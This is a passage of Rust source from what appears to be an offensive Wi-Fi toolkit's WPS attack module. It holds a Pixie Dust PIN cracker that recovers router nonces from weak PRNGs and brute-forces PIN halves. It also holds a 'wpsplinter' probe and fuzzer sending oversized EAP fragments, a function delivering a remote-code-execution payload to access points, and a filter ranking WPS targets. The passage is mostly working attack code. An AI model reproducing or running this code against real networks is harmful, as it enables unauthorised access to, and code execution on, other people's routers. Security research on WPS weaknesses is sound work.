/// 5. eCos simplest — ~33M candidates, seconds
/// 6. eCos Knuth — ~33M candidates, seconds
///
/// Returns (pin_string, mode_name) on success.
fn pixie_crack_enhanced(
    session: &WpsSession,
    shared: &SharedAdapter,
    events: &Arc<EventRing<WpsEvent>>,
    start: Instant,
    attack_id: AttackId,
) -> Option<(String, &'static str)> {
    // 1. Simple mode (existing fast path)
    push_event(shared, events, start, WpsEventKind::PixiePrngMode { mode: "simple".to_string() }, attack_id);
    if let Some(pin) = pixie_crack(session) {
        return Some((pin, "simple"));
    }

    // For PRNG recovery, we need the E-Nonce
    let e_nonce = &session.e_nonce;

    // 2. Ralink LFSR
    push_event(shared, events, start, WpsEventKind::PixiePrngMode { mode: "ralink-lfsr".to_string() }, attack_id);
    if let Some((e_s1, e_s2)) = crate::protocol::wps::pixie_recover_ralink(e_nonce) {
        if let Some(pin) = pixie_crack_with_secrets(session, &e_s1, &e_s2) {
            push_event(shared, events, start, WpsEventKind::PixiePrngRecovered {
                mode: "ralink-lfsr".to_string(), elapsed_ms: start.elapsed().as_millis() as u64,
            }, attack_id);
            return Some((pin, "ralink-lfsr"));
        }
    }

    // 3. eCos simple LCG
    push_event(shared, events, start, WpsEventKind::PixiePrngMode { mode: "ecos-simple".to_string() }, attack_id);
    if let Some((e_s1, e_s2)) = crate::protocol::wps::pixie_recover_ecos_simple(e_nonce) {
        if let Some(pin) = pixie_crack_with_secrets(session, &e_s1, &e_s2) {
            push_event(shared, events, start, WpsEventKind::PixiePrngRecovered {
                mode: "ecos-simple".to_string(), elapsed_ms: start.elapsed().as_millis() as u64,
            }, attack_id);
            return Some((pin, "ecos-simple"));
        }
    }

    // 4. Realtek timestamp (use current Unix time as center)
    push_event(shared, events, start, WpsEventKind::PixiePrngMode { mode: "realtek-timestamp".to_string() }, attack_id);
    let now_secs = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs() as u32;
    if let Some((e_s1, e_s2)) = crate::protocol::wps::pixie_recover_realtek_timestamp(e_nonce, now_secs) {
        if let Some(pin) = pixie_crack_with_secrets(session, &e_s1, &e_s2) {
            push_event(shared, events, start, WpsEventKind::PixiePrngRecovered {
                mode: "realtek-timestamp".to_string(), elapsed_ms: start.elapsed().as_millis() as u64,
            }, attack_id);
            return Some((pin, "realtek-timestamp"));
        }
    }

    // 5. eCos simplest
    push_event(shared, events, start, WpsEventKind::PixiePrngMode { mode: "ecos-simplest".to_string() }, attack_id);
    if let Some((e_s1, e_s2)) = crate::protocol::wps::pixie_recover_ecos_simplest(e_nonce) {
        if let Some(pin) = pixie_crack_with_secrets(session, &e_s1, &e_s2) {
            push_event(shared, events, start, WpsEventKind::PixiePrngRecovered {
                mode: "ecos-simplest".to_string(), elapsed_ms: start.elapsed().as_millis() as u64,
            }, attack_id);
            return Some((pin, "ecos-simplest"));
        }
    }

    // 6. eCos Knuth
    push_event(shared, events, start, WpsEventKind::PixiePrngMode { mode: "ecos-knuth".to_string() }, attack_id);
    if let Some((e_s1, e_s2)) = crate::protocol::wps::pixie_recover_ecos_knuth(e_nonce) {
        if let Some(pin) = pixie_crack_with_secrets(session, &e_s1, &e_s2) {
            push_event(shared, events, start, WpsEventKind::PixiePrngRecovered {
                mode: "ecos-knuth".to_string(), elapsed_ms: start.elapsed().as_millis() as u64,
            }, attack_id);
            return Some((pin, "ecos-knuth"));
        }
    }

    None
}

/// Crack PIN halves given known E-S1 and E-S2 values recovered from PRNG.
fn pixie_crack_with_secrets(session: &WpsSession, e_s1: &[u8; 16], e_s2: &[u8; 16]) -> Option<String> {
    // Brute force first half (0000-9999) against E-Hash1 using known E-S1
    for pin1 in 0u16..10000 {
        let half1_str = format!("{:04}", pin1);
        let psk1 = wps_hmac_sha256(&session.authkey, half1_str.as_bytes())?;
        let computed = wps_hmac_sha256_multi(
            &session.authkey,
            &[e_s1.as_ref(), &psk1[..16], &session.pke, &session.pubkey],
        )?;
        if computed == session.e_hash1 {
            // First half found, now crack second half with E-S2
            for pin2_3 in 0u16..1000 {
                let full7 = pin1 as u32 * 1000 + pin2_3 as u32;
                let chk = wps_pin_checksum(full7);
                let half2_str = format!("{:03}{}", pin2_3, chk);
                let psk2 = wps_hmac_sha256(&session.authkey, half2_str.as_bytes())?;
                let computed2 = wps_hmac_sha256_multi(
                    &session.authkey,
                    &[e_s2.as_ref(), &psk2[..16], &session.pke, &session.pubkey],
                )?;
                if computed2 == session.e_hash2 {
                    return Some(format!("{}{}", half1_str, half2_str));
                }
            }
        }
    }
    None
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Frame helpers
// ═══════════════════════════════════════════════════════════════════════════════

/// Build an 802.11 Data frame with LLC/SNAP + EAPOL wrapping for EAP payload.
/// Build an EAPOL-Start frame to trigger the AP's EAP authentication.
///
/// After association, the AP waits for this frame before sending EAP-Request/Identity.
/// Format: 802.11 Data (ToDS) + LLC/SNAP (0x888E) + EAPOL header (type=1 Start, len=0).
fn build_eap_fragment(id: u8, op: u8, flags: u8, declared_len: Option<u16>, payload: &[u8]) -> Vec<u8> {
    let mut eap = Vec::with_capacity(14 + payload.len());
    eap.push(2);
    eap.push(id);
    let mut len = 5 + 7 + 2 + payload.len();
    if flags & 0x02 != 0 { len += 2; }
    eap.extend_from_slice(&(len as u16).to_be_bytes());
    eap.push(254);
    eap.extend_from_slice(&crate::protocol::wps::WFA_VENDOR_ID);
    eap.extend_from_slice(&crate::protocol::wps::WFA_VENDOR_TYPE_SIMPLECONFIG);
    eap.push(op);
    eap.push(flags);
    if flags & 0x02 != 0 {
        let dl = declared_len.unwrap_or(0);
        eap.extend_from_slice(&dl.to_be_bytes());
    }
    eap.extend_from_slice(payload);
    eap
}

fn wpsplinter_check(shared: &SharedAdapter, reader: &crate::pipeline::PipelineSubscriber, bssid: MacAddress, ctx: &EnrolleeCtx, running: &Arc<AtomicBool>, tx_opts: &TxOptions, info: &Arc<Mutex<WpsInfo>>) {
    let mut payload = Vec::with_capacity(1024);
    let mut tlv = |t: u16, v: &[u8], out: &mut Vec<u8>| {
        out.extend_from_slice(&t.to_be_bytes());
        out.extend_from_slice(&(v.len() as u16).to_be_bytes());
        out.extend_from_slice(v);
    };
    tlv(0x104A, &[0x20], &mut payload);
    tlv(0x1022, &[0x04], &mut payload);
    let mut uuid = [0u8; 16]; let _ = getrandom::getrandom(&mut uuid);
    tlv(0x1047, &uuid, &mut payload);
    tlv(0x1020, ctx.our_mac.as_bytes(), &mut payload);
    let mut nonce = [0u8; 16]; let _ = getrandom::getrandom(&mut nonce);
    tlv(0x101A, &nonce, &mut payload);
    let remaining = 1024usize.saturating_sub(payload.len() + 4);
    tlv(0x1032, &vec![0x41u8; remaining], &mut payload);
    let eap_id = ctx.eap_id.wrapping_add(1);
    let eap = build_eap_fragment(eap_id, opcode::WSC_MSG, 0x03, Some(0xFFFF), &payload);
    let frame = build_data_frame(&bssid, &ctx.our_mac, &eap);
    reader.drain();
    tx_frame_repeat(shared, &frame, tx_opts, 3);
    inc_frames_sent(info);
    eprintln!("[wpsplinter] sent frag1 id={} payload={} frame={}", eap_id, payload.len(), frame.len());
    if std::env::var("ATLAS_WPS_FUZZ").is_ok() {
        thread::sleep(Duration::from_millis(250));
        for (flags, len) in [(0u8, 2000usize), (0x01u8, 1400usize), (0x01u8, 1400usize), (0x00u8, 2200usize)] {
            let huge = vec![0x41u8; len];
            let e2 = build_eap_fragment(eap_id.wrapping_add(1), opcode::WSC_MSG, flags, if flags & 2 != 0 { Some(0xFFFF) } else { None }, &huge);
            let f2 = build_data_frame(&bssid, &ctx.our_mac, &e2);
            eprintln!("[wpsplinter] fuzz flags={} payload={} frame={}", flags, len, f2.len());
            tx_frame_repeat(shared, &f2, tx_opts, 2);
            inc_frames_sent(info);
            thread::sleep(Duration::from_millis(120));
        }
        thread::sleep(Duration::from_secs(2));
        return;
    }
    let deadline = Instant::now() + Duration::from_secs(5);
    while Instant::now() < deadline && running.load(Ordering::SeqCst) {
        let rem = deadline.saturating_duration_since(Instant::now()).min(Duration::from_millis(1200));
        let Some(d) = wait_for_eap(reader, &bssid, rem, running) else { continue; };
        inc_frames_received(info);
        if d.len() >= 14 {
            eprintln!("[wpsplinter] got eap code={} id={} type={} op={} flags={} len={}", d[0], d[1], d[4], d[12], d[13], d.len());
            if d[0] == 1 && d[4] == 254 {
                if d[12] == opcode::WSC_START { continue; }
                if d[12] == opcode::WSC_FRAG_ACK { eprintln!("[wpsplinter] RESULT=VULNERABLE (FRAG_ACK)"); } else { eprintln!("[wpsplinter] RESULT=VULNERABLE_OR_RESPONSE op={}", d[12]); }
                return;
            }
        }
    }
    eprintln!("[wpsplinter] RESULT=NOT_VULN");
}

fn wpsplinter_send_rce(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ctx: &EnrolleeCtx,
    running: &Arc<AtomicBool>,
    tx_opts: &TxOptions,
    info: &Arc<Mutex<WpsInfo>>,
    eap_timeout: Duration,
) {
    let f1 = std::env::var("ATLAS_WPS_FRAG1").ok().and_then(|p| std::fs::read(p).ok());
    let f2 = std::env::var("ATLAS_WPS_FRAG2").ok().and_then(|p| std::fs::read(p).ok());
    let (Some(frag1), Some(frag2)) = (f1, f2) else { eprintln!("[wpsplinter] missing frag files"); return; };
    let mut eap_id = ctx.eap_id;
    let mut frag_ack = false;
    for attempt in 0..3 {
        let eap1 = build_eap_fragment(eap_id, opcode::WSC_MSG, 0x03, Some(0xFFFF), &frag1);
        let frame1 = build_data_frame(&bssid, &ctx.our_mac, &eap1);
        reader.drain();
        tx_frame_repeat(shared, &frame1, tx_opts, 1);
        inc_frames_sent(info);
        eprintln!("[wpsplinter] sent frag1 attempt={} id={} len={}", attempt, eap_id, frame1.len());
        let deadline = Instant::now() + eap_timeout.min(Duration::from_secs(5));
        while Instant::now() < deadline && running.load(Ordering::SeqCst) {
            let rem = deadline.saturating_duration_since(Instant::now()).min(Duration::from_millis(1000));
            if let Some(d) = wait_for_eap(reader, &bssid, rem, running) {
                inc_frames_received(info);
                if let Some(wsc) = parse_eap_wsc(&d) {
                    if wsc.op_code == opcode::WSC_FRAG_ACK {
                        eap_id = wsc.id;
                        frag_ack = true;
                        eprintln!("[wpsplinter] FRAG_ACK id={}", eap_id);
                        break;
                    }
                }
            }
        }
        if frag_ack { break; }
    }
    if !frag_ack { eprintln!("[wpsplinter] no FRAG_ACK; aborting RCE"); return; }
    let eap2 = build_eap_fragment(eap_id, opcode::WSC_MSG, 0x00, None, &frag2);
    let frame2 = build_data_frame(&bssid, &ctx.our_mac, &eap2);
    tx_frame_repeat(shared, &frame2, tx_opts, 1);
    inc_frames_sent(info);
    eprintln!("[wpsplinter] sent frag2 id={} len={}", eap_id, frame2.len());
    thread::sleep(Duration::from_millis(500));
    for attempt in 0..5u8 {
        let trig = vec![0u8; 16];
        let eap = build_eap_fragment(eap_id.wrapping_add(1 + attempt), opcode::WSC_MSG, 0x00, None, &trig);
        let frame = build_data_frame(&bssid, &ctx.our_mac, &eap);
        let _ = shared.tx_frame(&frame, tx_opts);
        inc_frames_sent(info);
        thread::sleep(Duration::from_millis(100));
    }
    thread::sleep(Duration::from_secs(2));
    eprintln!("[wpsplinter] RCE frames delivered");
}

fn build_eapol_start_frame(bssid: &MacAddress, our_mac: &MacAddress) -> Vec<u8> {
    let mut buf = Vec::with_capacity(24 + 8 + 4);

    // 802.11 Data header (ToDS)
    buf.push(fc::DATA);
    buf.push(fc_flags::TO_DS);
    buf.push(0x3A); buf.push(0x01); // Duration
    buf.extend_from_slice(bssid.as_bytes());  // Addr1 = BSSID (RA)
    buf.extend_from_slice(our_mac.as_bytes()); // Addr2 = SA
    buf.extend_from_slice(bssid.as_bytes());  // Addr3 = DA
    buf.push(0x00); buf.push(0x00); // Seq Control

    // LLC/SNAP (EAPOL ethertype 0x888E)
    buf.extend_from_slice(&[0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E]);

    // EAPOL header: Version=1/2, Type=1 (Start), Body Length=0
    buf.push(if std::env::var("ATLAS_EAPOL_V1").is_ok() { 0x01 } else { 0x02 }); // Version
    buf.push(0x01); // Type: EAPOL-Start
    buf.push(0x00); // Body length high
    buf.push(0x00); // Body length low

    buf
}

fn tx_frame_repeat(shared: &SharedAdapter, frame: &[u8], tx_opts: &TxOptions, copies: usize) {
    for i in 0..copies {
        let _ = shared.tx_frame(frame, tx_opts);
        if i + 1 < copies {
            thread::sleep(Duration::from_millis(20));
        }
    }
}

fn build_data_frame(bssid: &MacAddress, our_mac: &MacAddress, eap_data: &[u8]) -> Vec<u8> {
    static DATA_SEQ: std::sync::atomic::AtomicU16 = std::sync::atomic::AtomicU16::new(0);
    let mut buf = Vec::with_capacity(24 + 8 + 4 + eap_data.len());

    // 802.11 Data header (ToDS)
    buf.push(fc::DATA);
    buf.push(fc_flags::TO_DS);
    // Duration
    buf.push(0x3A);
    buf.push(0x01);
    // Addr1 = BSSID (RA)
    buf.extend_from_slice(bssid.as_bytes());
    // Addr2 = SA (our MAC)
    buf.extend_from_slice(our_mac.as_bytes());
    // Addr3 = DA (AP)
    buf.extend_from_slice(bssid.as_bytes());
    // Seq Control (incrementing sequence number)
    let seq = DATA_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed) & 0x0FFF;
    let sc = (seq << 4).to_le_bytes();
    buf.push(sc[0]);
    buf.push(sc[1]);

    // LLC/SNAP (8 bytes)
    buf.extend_from_slice(&[0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E]);

    // EAPOL header (4 bytes)
    buf.push(if std::env::var("ATLAS_EAPOL_V1").is_ok() { 0x01 } else { 0x02 }); // Version
    buf.push(0x00); // Type: EAP Packet
    buf.push((eap_data.len() >> 8) as u8);
    buf.push(eap_data.len() as u8);

    // EAP payload
    buf.extend_from_slice(eap_data);

    buf
}

/// Wait for a management frame of a specific subtype from a BSSID.
fn wait_for_mgmt(
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: &MacAddress,
    subtype: u8,
    timeout: Duration,
    running: &Arc<AtomicBool>,
) -> Option<Vec<u8>> {
    let deadline = Instant::now() + timeout;

    while Instant::now() < deadline && running.load(Ordering::SeqCst) {
        let remaining = deadline.saturating_duration_since(Instant::now());
        let poll = remaining.min(Duration::from_millis(200));

        if let Some(frame) = reader.recv_timeout(poll) {
            // Use pre-parsed frame fields instead of raw byte parsing
            if frame.frame_type == 0 && frame.frame_subtype == subtype {
                if frame.addr2.as_ref() == Some(bssid) {
                    return Some(frame.raw.to_vec());
                }
            }
        }
    }
    None
}

/// Wait for an EAP frame from the AP (Data frame with LLC/SNAP + EAPOL).
///
/// Uses `ieee80211::eapol::LLC_SNAP` and `eapol::parse_header()` from the
/// protocol layer instead of hardcoding LLC/SNAP bytes and EAPOL parsing.
fn wait_for_eap(
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: &MacAddress,
    timeout: Duration,
    running: &Arc<AtomicBool>,
) -> Option<Vec<u8>> {
    use crate::core::parsed_frame::{FrameBody, DataPayload, DataDirection};
    use crate::protocol::eapol::{self as eapol_parser, ParsedEapol};
    use std::io::Write;

    let deadline = Instant::now() + timeout;
    let mut frame_count = 0u32;
    let mut data_count = 0u32;
    let mut eapol_count = 0u32;

    // Debug logging to file
    let mut dbg = std::fs::OpenOptions::new()
        .create(true).append(true)
        .open("/tmp/wifikit_wps_eap_debug.txt")
        .ok();
    if let Some(ref mut f) = dbg {
        let _ = writeln!(f, "\n=== wait_for_eap: bssid={} timeout={:?} ===", bssid, timeout);
    }

    while Instant::now() < deadline && running.load(Ordering::SeqCst) {
        let remaining = deadline.saturating_duration_since(Instant::now());
        let poll = remaining.min(Duration::from_millis(200));

        if let Some(frame) = reader.recv_timeout(poll) {
            frame_count += 1;

            // Log ALL frame types we see
            match &frame.body {
                FrameBody::Data { bssid: b, payload, direction, .. } => {
                    data_count += 1;
                    let is_our_bssid = b == bssid;
                    let is_from_ap = *direction == DataDirection::FromAp;
                    if let Some(ref mut f) = dbg {
                        let _ = writeln!(f, "  [{}] DATA bssid={} ours={} payload={:?} raw_len={}",
                            frame_count, b, is_our_bssid,
                            match payload {
                                DataPayload::Eapol(ParsedEapol::Key { .. }) => "EAPOL-Key",
                                DataPayload::Eapol(ParsedEapol::Eap { .. }) => "EAPOL-Eap",
                                DataPayload::Eapol(ParsedEapol::Start { .. }) => "EAPOL-Start",
                                DataPayload::Eapol(ParsedEapol::Logoff { .. }) => "EAPOL-Logoff",
                                DataPayload::Null => "Null",
                                DataPayload::Encrypted => "Encrypted",
                                DataPayload::Llc { .. } => "Llc",
                                DataPayload::Other => "Other",
                            },
                            frame.raw.len());
                    }
                    // Hex dump frames addressed to us that aren't parsed as EAPOL
                    if is_our_bssid && !matches!(payload, DataPayload::Null) && !matches!(payload, DataPayload::Eapol(_)) {
                        if let Some(ref mut f) = dbg {
                            let raw = &frame.raw;
                            let _ = writeln!(f, "  >>> MYSTERY FRAME from target, {} bytes, is_qos={}, fc={:02x}{:02x}",
                                raw.len(), frame.is_qos,
                                if raw.len() > 0 { raw[0] } else { 0 },
                                if raw.len() > 1 { raw[1] } else { 0 });
                            // Dump first 48 bytes hex
                            let dump_len = raw.len().min(48);
                            let hex: String = raw[..dump_len].iter().map(|b| format!("{:02x}", b)).collect::<Vec<_>>().join(" ");
                            let _ = writeln!(f, "  >>> HEX: {}", hex);
                            // Show bytes at LLC/SNAP offset
                            let llc_off: usize = if frame.is_qos { 26 } else { 24 };
                            if raw.len() > llc_off + 8 {
                                let llc_hex: String = raw[llc_off..llc_off+8].iter().map(|b| format!("{:02x}", b)).collect::<Vec<_>>().join(" ");
                                let _ = writeln!(f, "  >>> LLC@{}: {}", llc_off, llc_hex);
                            }
                        }
                    }

                    // Check for EAP packet from our BSSID
                    if let DataPayload::Eapol(ParsedEapol::Eap { .. }) = payload {
                        eapol_count += 1;
                        if !is_our_bssid || !is_from_ap { continue; }

                        if let Some(ref mut f) = dbg {
                            let _ = writeln!(f, "  >>> MATCH! EAP from our BSSID");
                        }

                        // Extract raw EAP bytes (after LLC/SNAP + EAPOL header) from raw frame
                        let llc_off: usize = if frame.is_qos { 26 } else { 24 };
                        let eapol_off = llc_off + 8; // skip LLC/SNAP
                        let eap_off = eapol_off + eapol_parser::HEADER_LEN; // skip EAPOL header
                        if eap_off < frame.raw.len() {
                            if let Some(ref mut f) = dbg {
                                let _ = writeln!(f, "  >>> Returning EAP data, {} bytes", frame.raw.len() - eap_off);
                            }
                            return Some(frame.raw[eap_off..].to_vec());
                        }
                    }
                }
                other => {
                    // Log non-data frames briefly
                    if frame_count <= 20 || frame_count % 100 == 0 {
                        if let Some(ref mut f) = dbg {
                            let body_type = format!("{:?}", std::mem::discriminant(other));
                            let _ = writeln!(f, "  [{}] {} raw_len={}", frame_count, body_type, frame.raw.len());
                        }
                    }
                }
            }
        }
    }

    if let Some(ref mut f) = dbg {
        let elapsed = (Instant::now() - (deadline - timeout)).as_millis();
        let reason = if !running.load(Ordering::SeqCst) {
            "STOPPED (running=false)"
        } else {
            "TIMEOUT"
        };
        let _ = writeln!(f, "=== {}: {} frames seen, {} data, {} eapol, {}ms elapsed ===",
            reason, frame_count, data_count, eapol_count, elapsed);
    }
    None
}

/// Extract WPS Config Error from a WSC message body.
fn extract_config_error(wps_body: &[u8]) -> Option<u16> {
    let data = tlv_find(wps_body, attr::CONFIG_ERROR)?;
    if data.len() == 2 {
        Some(u16::from_be_bytes([data[0], data[1]]))
    } else {
        None
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Cleanup helpers
// ═══════════════════════════════════════════════════════════════════════════════

fn send_nack(
    shared: &SharedAdapter,
    session: &WpsSession,
    bssid: &MacAddress,
    tx_opts: &TxOptions,
    info: &Arc<Mutex<WpsInfo>>,
    _events: &Arc<EventRing<WpsEvent>>,
    _start: Instant,
) {
    let nack_body = build_wsc_nack(&session.e_nonce, &session.r_nonce, 0);
    let nack_eap = build_eap_wsc_msg(session.eap_id, opcode::WSC_NACK, &nack_body);
    let nack_frame = build_data_frame(bssid, &session.our_mac, &nack_eap);
    let _ = shared.tx_frame(&nack_frame, tx_opts);
    inc_frames_sent(info);
}

fn send_disassoc(
    shared: &SharedAdapter,
    bssid: MacAddress,
    tx_opts: &TxOptions,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    start: Instant,
    attack_id: AttackId,
) {
    let disassoc = frames::build_disassoc(
        &bssid,
        &bssid,
        &bssid,
        ReasonCode::DisassocLeaving,
    );
    let _ = shared.tx_frame(&disassoc, tx_opts);
    inc_frames_sent(info);
    push_event(shared, events, start, WpsEventKind::DisassocSent { bssid }, attack_id);
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Info/Event helpers
// ═══════════════════════════════════════════════════════════════════════════════

fn push_event(
    shared: &SharedAdapter,
    events: &Arc<EventRing<WpsEvent>>,
    start: Instant,
    kind: WpsEventKind,
    attack_id: AttackId,
) {
    let seq = events.seq() + 1;
    let timestamp = start.elapsed();

    // Emit into the delta stream
    shared.emit_updates(vec![StoreUpdate::AttackEvent {
        id: attack_id,
        seq,
        timestamp,
        event: AttackEventKind::Wps(kind.clone()),
    }]);

    // Push to legacy EventRing (still consumed by CLI polling path)
    events.push(WpsEvent { seq, timestamp, kind });
}

fn set_phase(
    shared: &SharedAdapter,
    info: &Arc<Mutex<WpsInfo>>,
    phase: WpsPhase,
    attack_id: AttackId,
) {
    // Emit phase change into the delta stream
    shared.emit_updates(vec![StoreUpdate::AttackPhaseChanged {
        id: attack_id,
        phase: phase.to_attack_phase(),
    }]);

    // Update legacy Info struct (still consumed by CLI polling path)
    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
    i.phase = phase;
    i.elapsed = i.start_time.elapsed();
}

fn set_status(info: &Arc<Mutex<WpsInfo>>, status: WpsStatus) {
    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
    i.status = status;
}

fn set_detail(info: &Arc<Mutex<WpsInfo>>, detail: &str) {
    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
    i.detail = detail.to_string();
    i.wait_timeout = None;
}

/// Set detail with a timeout progress bar.
fn set_detail_wait(info: &Arc<Mutex<WpsInfo>>, detail: &str, timeout: Duration) {
    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
    i.detail = detail.to_string();
    i.wait_started = Instant::now();
    i.wait_timeout = Some(timeout);
}

fn emit_counters(
    shared: &SharedAdapter,
    attack_id: AttackId,
    info: &Arc<Mutex<WpsInfo>>,
    start: Instant,
    tx_fb: &crate::core::TxFeedback,
) {
    let mut info = info.lock().unwrap_or_else(|e| e.into_inner());
    let elapsed_secs = start.elapsed().as_secs_f64();
    if elapsed_secs > 0.0 {
        info.frames_per_sec = info.frames_sent as f64 / elapsed_secs;
    }
    shared.emit_updates(vec![StoreUpdate::AttackCountersUpdate {
        id: attack_id,
        frames_sent: info.frames_sent,
        frames_received: info.frames_received,
        frames_per_sec: info.frames_per_sec,
        elapsed: start.elapsed(),
        tx_feedback: tx_fb.snapshot(),
    }]);
}

fn inc_frames_sent(info: &Arc<Mutex<WpsInfo>>) {
    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
    i.frames_sent += 1;
}

fn inc_frames_received(info: &Arc<Mutex<WpsInfo>>) {
    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
    i.frames_received += 1;
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Target filtering — select WPS-enabled APs from scanner results
// ═══════════════════════════════════════════════════════════════════════════════

use crate::store::WpsState;

/// Filter scanner APs to those eligible for WPS attack.
///
/// Selection criteria:
///   - WPS state is Configured or NotConfigured (not None)
///   - AP is not already known to be WPS-locked
///   - RSSI above minimum threshold (if specified)
///
/// Returns sorted by RSSI (strongest first — best chance of success).
pub fn filter_wps_targets(aps: &[Ap], rssi_min: i8) -> Vec<Ap> {
    let mut targets: Vec<Ap> = aps.iter()
        .filter(|ap| {
            matches!(ap.wps_state, WpsState::Configured | WpsState::NotConfigured)
                && !ap.wps_locked
                && ap.rssi >= rssi_min
        })
        .cloned()
        .collect();

    // Sort by RSSI descending (strongest first)
    targets.sort_by(|a, b| b.rssi.cmp(&a.rssi));
    targets
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Tests
// ═══════════════════════════════════════════════════════════════════════════════

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_wps_attack_type_names() {
        assert_eq!(WpsAttackType::PixieDust.name(), "Pixie Dust");
        assert_eq!(WpsAttackType::BruteForce.short_name(), "brute");
        assert_eq!(WpsAttackType::NullPin.short_name(), "null-pin");
    }

    #[test]
    fn test_wps_params_default() {
        let p = WpsParams::default();
        assert_eq!(p.attack_type, WpsAttackType::PixieDust);
        assert_eq!(p.eap_timeout, Duration::from_millis(5000));
        assert_eq!(p.auth_retries, 3);
        assert_eq!(p.assoc_retries, 3);
        assert!(p.disassoc_after);
        assert!(!p.rotate_mac);
        assert_eq!(p.device_name, "WPS Client");
        assert_eq!(p.manufacturer, "Broadcom");
    }

    #[test]
    fn test_wps_info_default() {
        let info = WpsInfo::default();
        assert_eq!(info.phase, WpsPhase::Idle);
        assert!(!info.running);
        assert_eq!(info.frames_sent, 0);
        assert_eq!(info.status, WpsStatus::InProgress);
    }

    #[test]
    fn test_wps_session_new() {
        let mac = MacAddress::new([0x8C, 0x88, 0x2B, 0x01, 0x02, 0x03]);
        let session = WpsSession::new(mac, vec![0; 192], vec![0; 192]);
        assert_eq!(session.our_mac, mac);
        assert_eq!(session.pin, "12345670");
        assert!(!session.has_keys);
        assert!(!session.has_e_s1);
    }

    #[test]
    fn test_wps_session_reset() {
        let mac = MacAddress::new([0x8C, 0x88, 0x2B, 0x01, 0x02, 0x03]);
        let mut session = WpsSession::new(mac, vec![0; 192], vec![0; 192]);
        session.has_keys = true;
        session.has_e_s1 = true;
        session.e_nonce = [0xFF; 16];

        session.reset_for_new_attempt();

        assert!(!session.has_keys);
        assert!(!session.has_e_s1);
        // r_nonce should be different (randomized) — it's ours now
        assert_ne!(session.r_nonce, [0; 16]);
        // privkey/pubkey should be preserved
        assert_eq!(session.privkey.len(), 192);
    }

    #[test]
    fn test_build_data_frame() {
        let bssid = MacAddress::new([0x7C, 0x10, 0xC9, 0x03, 0x10, 0xE0]);
        let our_mac = MacAddress::new([0x8C, 0x88, 0x2B, 0x01, 0x02, 0x03]);
        let eap = vec![0x01, 0x02, 0x03];

        let frame = build_data_frame(&bssid, &our_mac, &eap);

        // 24 (header) + 8 (LLC) + 4 (EAPOL) + 3 (EAP) = 39
        assert_eq!(frame.len(), 39);
        assert_eq!(frame[0], fc::DATA);
        assert_eq!(frame[1], fc_flags::TO_DS);
        // Addr1 = BSSID
        assert_eq!(&frame[4..10], bssid.as_bytes());
        // Addr2 = our MAC
        assert_eq!(&frame[10..16], our_mac.as_bytes());
        // LLC/SNAP
        assert_eq!(&frame[24..32], &[0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E]);
        // EAPOL header
        assert_eq!(frame[32], 0x01); // Version
        assert_eq!(frame[33], 0x00); // Type
        assert_eq!(u16::from_be_bytes([frame[34], frame[35]]), 3); // Length
        // EAP payload
        assert_eq!(&frame[36..39], &[0x01, 0x02, 0x03]);
    }

    #[test]
    fn test_pixie_crack_with_zero_nonces() {
        // Test the offline cracker with a known PIN and zero E-S1/E-S2.
        // As Registrar: we crack AP's E-Hash using predicted E-S1 values.
        let pin = wps_pin_from_halves(1234, 567);
        assert_eq!(pin.len(), 8, "PIN must be 8 digits");

        let mac = MacAddress::new([0x8C, 0x88, 0x2B, 0x01, 0x02, 0x03]);
        let mut session = WpsSession::new(mac, vec![2; 192], vec![3; 192]);
        // pubkey = PKr (ours), pke = PKe (AP's)
        session.pke = vec![4; 192];
        session.authkey = [0x42; 32];

        let half1 = &pin.as_bytes()[..4];
        let half2 = &pin.as_bytes()[4..8];

        let psk1 = wps_hmac_sha256(&session.authkey, half1).unwrap();
        let psk2 = wps_hmac_sha256(&session.authkey, half2).unwrap();

        // Simulate AP's E-Hash with zero E-S1/E-S2 (weak implementation)
        let zero16 = [0u8; 16];
        // E-Hash1 = HMAC(AuthKey, E-S1 || PSK1[0:16] || PKe || PKr)
        session.e_hash1 = wps_hmac_sha256_multi(
            &session.authkey,
            &[&zero16, &psk1[..16], &session.pke, &session.pubkey],
        ).unwrap();
        session.e_hash2 = wps_hmac_sha256_multi(
            &session.authkey,
            &[&zero16, &psk2[..16], &session.pke, &session.pubkey],
        ).unwrap();

        let result = pixie_crack(&session);
        assert!(result.is_some(), "Pixie crack should find the PIN");
        assert_eq!(result.unwrap(), pin);
    }

    #[test]
    fn test_extract_config_error() {
        let mut builder = WpsTlvBuilder::new();
        builder.put_u16(attr::CONFIG_ERROR, 15); // Setup Locked
        let data = builder.finish();

        assert_eq!(extract_config_error(&data), Some(15));
    }

    #[test]
    fn test_extract_config_error_none() {
        let data = []; // empty
        assert_eq!(extract_config_error(&data), None);
    }

    #[test]
    fn test_all_phases_exist() {
        // Verify all phases can be created and default is Idle
        let phase = WpsPhase::default();
        assert_eq!(phase, WpsPhase::Idle);
        // Just verify they all exist and are distinct
        let phases = vec![
            WpsPhase::KeyGeneration,
            WpsPhase::Authenticating,
            WpsPhase::Associating,
            WpsPhase::EapIdentity,
            WpsPhase::WscStart,
            WpsPhase::M1Received,
            WpsPhase::M2Sent,
            WpsPhase::M3Received,
            WpsPhase::M4Sent,
            WpsPhase::PixieCracking,
            WpsPhase::M5Received,
            WpsPhase::M6Sent,
            WpsPhase::M7Received,
            WpsPhase::BruteForcePhase1,
